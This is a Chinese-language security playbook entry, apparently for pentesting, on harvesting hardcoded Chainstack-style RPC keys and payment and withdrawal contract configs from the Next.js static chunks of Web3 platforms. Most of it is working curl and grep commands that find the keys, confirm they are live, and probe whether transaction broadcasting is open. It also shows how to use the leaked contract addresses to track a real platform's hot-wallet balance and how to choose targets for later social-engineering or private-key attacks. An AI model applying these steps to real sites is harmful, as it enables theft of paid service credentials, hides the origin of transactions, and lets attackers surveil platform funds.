# Web3 前端静态 chunk 硬编码第三方托管 RPC 密钥（Chainstack 型）+ 收款/提现合约配置

## 1. 目标形态

- Web3 DApp / 钱包 / 质押 / 支付平台，前端 Next.js（App Router）。
- 支付或链切换配置里写死各链 RPC 与合约地址：

```js
{"key":"eth","name":"Ethereum","chainId":1,
 "rpcUrl":"https://ethereum-mainnet.core.chainstack.com/<PROJECT_KEY>",
 "paymentConfig":{"contractAddress":"0x...","tokens":{"USDT":"0xdAC1..."},"startBlock":25043563},
 "withdrawalConfig":{"contractAddress":"0x..."}}
{"key":"bsc","name":"BSC","chainId":56,
 "rpcUrl":"https://bsc-mainnet.core.chainstack.com/<PROJECT_KEY>",
 "paymentConfig":{"contractAddress":"0x...","tokens":{"USDT":"0x55d3..."},"startBlock":96907616}}
```

- Chainstack 的鉴权方式是「路径即凭据」：`https://<chain>-mainnet.core.chainstack.com/<project-key>`，
  不需要额外 header。拿到 URL 即拿到该项目节点的调用权。
- 同一份 JSON 里的 `contractAddress` / `startBlock`（`PAYMENT_SCAN` / `WITHDRAWAL_SCAN` 游标语义）
  让外部者能完整复刻平台的扫块与资金归集监控逻辑。

## 2. 前置条件

- 目标站点公开可达；无需账号 / Cookie / Token。
- 任意 HTTP 客户端。本机有 HTTP 代理时可能按 Host 分流拿到代理页或 TLS 重置，
  优先 `curl --noproxy '*'` 或 `requests.Session().trust_env = False`。

## 3. 定位与提取

1) 拉首页取 Next.js chunk 清单（hash 随构建变化，不要写死文件名）：

```bash
curl -sS --noproxy '*' 'https://<TARGET>/' -o index.html
grep -oE '/_next/static/chunks/[A-Za-z0-9_./-]+\.js' index.html | sort -u
```

App Router 站点常把全局配置放在 `/_next/static/chunks/app/layout-<hash>.js`，
但不要只抓首页直接引用的几个 chunk —— 按构建清单（webpack runtime / manifest）全量遍历更稳。

2) 在 chunk 里 grep 凭据与合约配置：

```bash
curl -sS --noproxy '*' 'https://<TARGET>/_next/static/chunks/app/layout-<hash>.js' -o layout.js
grep -oE 'https://[a-z0-9-]+-mainnet\.core\.chainstack\.com/[A-Za-z0-9]+' layout.js | sort -u
grep -oE '"(rpcUrl|contractAddress|startBlock|withdrawal[A-Za-z]*)"[^,}]*' layout.js
```

命中的 URL 直接就是可用凭据，路径末段即项目 key。
同一模式适用于其它「路径或 query 即 key」的托管 RPC：

- Nodereal：`https://<chain>-mainnet.nodereal.io/v1/<key>`
- Ankr / QuickNode：`?apikey=` 形式
- 把域名与正则换掉即可。

## 4. 验活（只读、无副作用）

```bash
# ETH 主网
curl -sS --noproxy '*' -X POST 'https://ethereum-mainnet.core.chainstack.com/<KEY>' \
  -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"eth_chainId","params":[]}'
# 期望 {"jsonrpc":"2.0","id":1,"result":"0x1"}

# BSC 主网
curl -sS --noproxy '*' -X POST 'https://bsc-mainnet.core.chainstack.com/<KEY>' \
  -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"eth_chainId","params":[]}'
# 期望 {"jsonrpc":"2.0","id":1,"result":"0x38"}

# 读真实出块数据，证明不是空壳/假响应
# 同体把 method 换成 eth_blockNumber → result 为当前高度，且随区块时间增长
```

能力边界探针（只做判据，不上链广播）：

```bash
# 托管节点不持私钥
-d '{"jsonrpc":"2.0","id":1,"method":"eth_accounts","params":[]}'      # 期望 {"result":[]}
# 广播方法是否开放：对畸形交易应报反序列化错误，而非 method not found
-d '{"jsonrpc":"2.0","id":1,"method":"eth_sendRawTransaction","params":["0x00"]}'
# 实测回显 -32600 "reading transaction object failed ... error unmarshalling" ⇒ 通道开放
```

## 5. 用泄露配置做链上只读核对（证明可复刻资金监控）

拿到 `paymentConfig` / `withdrawalConfig` 后，对 USDT 合约调 `balanceOf`：

```bash
curl -sS --noproxy '*' -X POST 'https://<RPC_ENDPOINT>' -H 'Content-Type: application/json' -d '{
  "jsonrpc":"2.0","id":1,"method":"eth_call","params":[
   {"to":"<USDT_CONTRACT>","data":"0x70a08231000000000000000000000000<ADDR_NO_0x>"},"latest"]}'
```

- `0x70a08231` = `balanceOf(address)` 选择器，后接左补零到 32 字节的地址。
- 返回 32 字节 hex；按该链 USDT 精度换算（ERC20/BEP20 USDT 通常 18 位，部分为 6 位，先查 `decimals()`）。
- 实测样例：提现合约 `0x68f0...8D7af` 在目标链上余额 `0x6f0e450e79b08b330000` ≈ 524,445.91 USDT，
  三链收款合约余额均为 0 → 收款已归集、热钱包集中持仓，属可长期跟踪的资金面。

## 6. 判据

| 观测 | 结论 |
|---|---|
| chunk 中 `rpcUrl` 明文含 `*.core.chainstack.com/<key>` | 前端凭据泄露 |
| 同时出现 `contractAddress` / `startBlock` | 收款/提现链路配置一并外泄，可复刻资金监控 |
| `eth_chainId` 返回该端点对应链 id（0x1 / 0x38 / …） | key 有效 |
| `eth_blockNumber` 返回真实高度且随时间增长 | 端点为活体主网节点，非缓存/伪造 |
| `eth_accounts` 为 `[]` | 节点不托管私钥，影响上限止于配额与观测 |
| 401 / 403 / "invalid project id" / 配额耗尽 | key 已失效或限额；泄露事实仍成立，但「当前可用」不成立 |

## 7. 影响面（写到能说服人，但不要实际滥用）

- 盗用项目方付费 RPC 配额；可调用归档 / trace 类重方法
  （`debug_traceTransaction`、`trace_*`）做链上取证或放大消耗，严重时平台自身扫块失败（充值不到账/提现延迟）。
- 可经该端点广播原始交易（`eth_sendRawTransaction`），使交易来源表现为项目节点。
  验证阶段**只用 `eth_chainId` / `eth_blockNumber` 这类只读方法**，禁止真实广播。
- 合约地址 + 起始高度外泄 ⇒ 可无成本、隐蔽地持续监控收款归集与提现热钱包余额，为后续社工/私钥侧攻击提供精确目标。
- 不会直接拿到私钥 / 助记词：托管节点的 `eth_accounts` 通常返回 `[]`，不构成直接资金控制。

## 8. 常见失败原因

1. **写死旧 chunk 文件名** → 新构建 404。必须从 index.html / manifest 现取 hash。
2. **只拉首页引用的 chunk** → App Router 的 layout chunk 在 `/_next/static/chunks/app/` 下，
   按 chunk 清单遍历。
3. **只 grep `rpcUrl` 字面量** → 压缩后可能被拆成对象常量或变量，改 grep `chainstack.com`、`rpc`、`contractAddress` 等关键字。
4. **走本地代理** → 按 Host 分流返回 403 / 空包 / TLS 中断，误判「不可达」。改用 `--noproxy '*'` / `trust_env=False`。
5. **把 401 当「无漏洞」** → 「泄露」与「当前有效」是两个独立结论，分开写。

## 9. 与其它同类条目的区别

- 本条是**第三方托管 RPC 的项目级访问 key**（路径即凭据）+ 支付合约配置，与前端硬编码的签名私钥、AES 通道密钥、
  Pinata 账号密钥不是同一面；价值在于配额滥用 / 隐藏交易来源 / 资金面持续观测，而不是直接签名伪造。